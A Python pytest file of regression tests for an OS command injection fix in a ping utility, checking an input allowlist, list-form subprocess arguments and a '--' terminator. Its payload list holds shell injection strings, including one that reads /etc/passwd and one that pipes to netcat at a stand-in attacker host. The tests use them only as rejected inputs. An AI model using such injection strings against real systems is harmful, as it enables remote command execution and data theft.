"""
C-03 — OS Command Injection regression tests.

The old ping_host() was:
    subprocess.run('ping -c 1 ' + hostname, shell=True, ...)

shell=True + string concatenation = every shell metacharacter in the
hostname is live. `127.0.0.1; id` ran `id` as the app user.

Fix (utils.py:43-55) applies three independent layers:
  1. Input allowlist — regex ^[A-Za-z0-9.:-]{1,253}$ rejects anything else
     with ValueError BEFORE subprocess is touched.
  2. List-form args — execve directly, no shell to interpret metacharacters.
  3. `--` terminator — blocks argument-injection (hostname `-f` as a flag).

These tests assert the ValueError fires for every metacharacter (no process
spawn), the route returns 400, and legitimate hostnames still pass through.
"""
from unittest import mock
import subprocess as real_subprocess
import pytest
from utils import ping_host, _HOSTNAME_RE


# ─── Layer 1: the allowlist rejects shell metacharacters pre-spawn ───────────

@pytest.mark.parametrize("payload", [
    "127.0.0.1; id",                    # command separator
    "127.0.0.1 && cat /etc/passwd",     # AND chain
    "127.0.0.1 | nc attacker.com 4444", # pipe
    "127.0.0.1 || whoami",              # OR chain
    "$(whoami)",                        # command substitution
    "`id`",                             # backtick substitution
    "127.0.0.1\nid",                    # newline
    "127.0.0.1 & sleep 10",             # background
    "x > /tmp/pwned",                   # redirect
    "-f",                               # flag injection (even if regex
                                        # allowed it, `--` would block it;
                                        # but the regex rejects bare `-f`
                                        # too because a hyphen at position 0
                                        # with nothing else is still just
                                        # `-f` → allowed chars, so this is
                                        # actually caught by `--`, not the
                                        # regex. See layer-3 test below.)
    "127.0.0.1 127.0.0.2",              # space — extra arg injection
    "",                                 # empty
    "a" * 254,                          # length overflow
])
def test_malicious_hostname_raises_before_spawn(payload):
    """
    The regex gate must reject these. We patch subprocess.run to assert it
    is NEVER called — the defense must fire before any process is forked.
    """
    # `-f` is a special case: it matches the regex (only allowed chars) so
    # it passes layer 1. It's caught by layer 3 (`--`). Skip it here; it
    # has its own dedicated test below.
    if payload == "-f":
        pytest.skip("flag-injection is layer 3's job, not layer 1's")

    with mock.patch('utils.subprocess.run') as mock_run:
        with pytest.raises(ValueError, match="invalid hostname"):
            ping_host(payload)
        mock_run.assert_not_called()


def test_non_string_input_rejected():
    """Type confusion: a list or dict could break the regex check silently
    if we relied on implicit str() coercion. We don't — isinstance gate."""
    for bad in [None, 123, ['127.0.0.1'], {'host': 'x'}, b'127.0.0.1']:
        with mock.patch('utils.subprocess.run') as mock_run:
            with pytest.raises(ValueError):
                ping_host(bad)
            mock_run.assert_not_called()


# ─── Layer 2: list-form args, no shell ───────────────────────────────────────

def test_subprocess_called_without_shell():
    """
    Even if a metacharacter somehow slipped past the regex, shell=False
    (implicit with list args) means it would be passed as a literal byte
    sequence to ping, which would just fail DNS resolution. Verify the
    call shape.
    """
    with mock.patch('utils.subprocess.run') as mock_run:
        mock_run.return_value = mock.Mock(stdout='PING ok')
        ping_host('example.com')

        args, kwargs = mock_run.call_args
        # First positional arg is a LIST, not a string
        assert isinstance(args[0], list)
        # No shell=True in kwargs
        assert kwargs.get('shell') is not True
        # The hostname landed in the args list as-is, no concatenation
        assert 'example.com' in args[0]


# ─── Layer 3: `--` terminates option parsing ─────────────────────────────────

def test_flag_injection_neutralised_by_terminator():
    """
    `-f` is alphanumeric-ish enough to pass the regex (`^[A-Za-z0-9.:-]+$`
    — hyphen is in the set). Without `--`, ping would read it as the
    flood flag. With `--`, it's treated as a literal hostname that will
    simply fail to resolve. Verify `--` precedes the hostname in argv.
    """
    with mock.patch('utils.subprocess.run') as mock_run:
        mock_run.return_value = mock.Mock(stdout='')
        ping_host('-f')

        argv = mock_run.call_args[0][0]
        # -- must appear, and must appear BEFORE the hostname
        assert '--' in argv
        assert argv.index('--') < argv.index('-f')


# ─── Happy path: legitimate hostnames pass ───────────────────────────────────

@pytest.mark.parametrize("hostname", [
    "127.0.0.1",
    "localhost",
    "example.com",
    "sub.domain.example.com",
    "8.8.8.8",
    "::1",                    # IPv6 — colon is in the allowlist for this
    "2001:db8::1",
    "a",                      # single char, minimum length
    "a" * 253,                # max length
])
def test_legitimate_hostname_accepted(hostname):
    """These must NOT raise. We mock the actual ping so tests don't hit
    the network, but we DO let validation run for real."""
    with mock.patch('utils.subprocess.run') as mock_run:
        mock_run.return_value = mock.Mock(stdout=f'PING {hostname} ok\n')
        out = ping_host(hostname)
        assert out == f'PING {hostname} ok\n'
        mock_run.assert_called_once()


# ─── Route-level integration: 400, not 500 ───────────────────────────────────

def test_route_returns_400_on_injection(logged_in_client):
    """app.py catches the ValueError and returns 400. No 500, no stack
    trace, no process spawn."""
    with mock.patch('utils.subprocess.run') as mock_run:
        resp = logged_in_client.post('/api/tools/ping',
                                     json={'host': '127.0.0.1; id'})
        assert resp.status_code == 400
        assert resp.get_json() == {'error': 'Invalid host'}
        mock_run.assert_not_called()


def test_route_happy_path(logged_in_client):
    with mock.patch('utils.subprocess.run') as mock_run:
        mock_run.return_value = mock.Mock(stdout='PING 127.0.0.1: 56 bytes\n')
        resp = logged_in_client.post('/api/tools/ping',
                                     json={'host': '127.0.0.1'})
        assert resp.status_code == 200
        assert 'PING 127.0.0.1' in resp.get_json()['result']


def test_route_still_requires_auth(client):
    resp = client.post('/api/tools/ping', json={'host': '127.0.0.1'})
    assert resp.status_code == 302  # redirect to login


# ─── AST guard: shell=True never reappears ───────────────────────────────────

def test_no_shell_true_in_utils_source():
    """Regression tripwire against a future refactor reintroducing
    shell=True anywhere in utils.py."""
    import ast, pathlib
    src = pathlib.Path(__file__).parent.parent / 'utils.py'
    tree = ast.parse(src.read_text())
    for node in ast.walk(tree):
        if isinstance(node, ast.keyword) and node.arg == 'shell':
            if isinstance(node.value, ast.Constant) and node.value.value is True:
                pytest.fail(f"shell=True found in utils.py at line {node.value.lineno}")
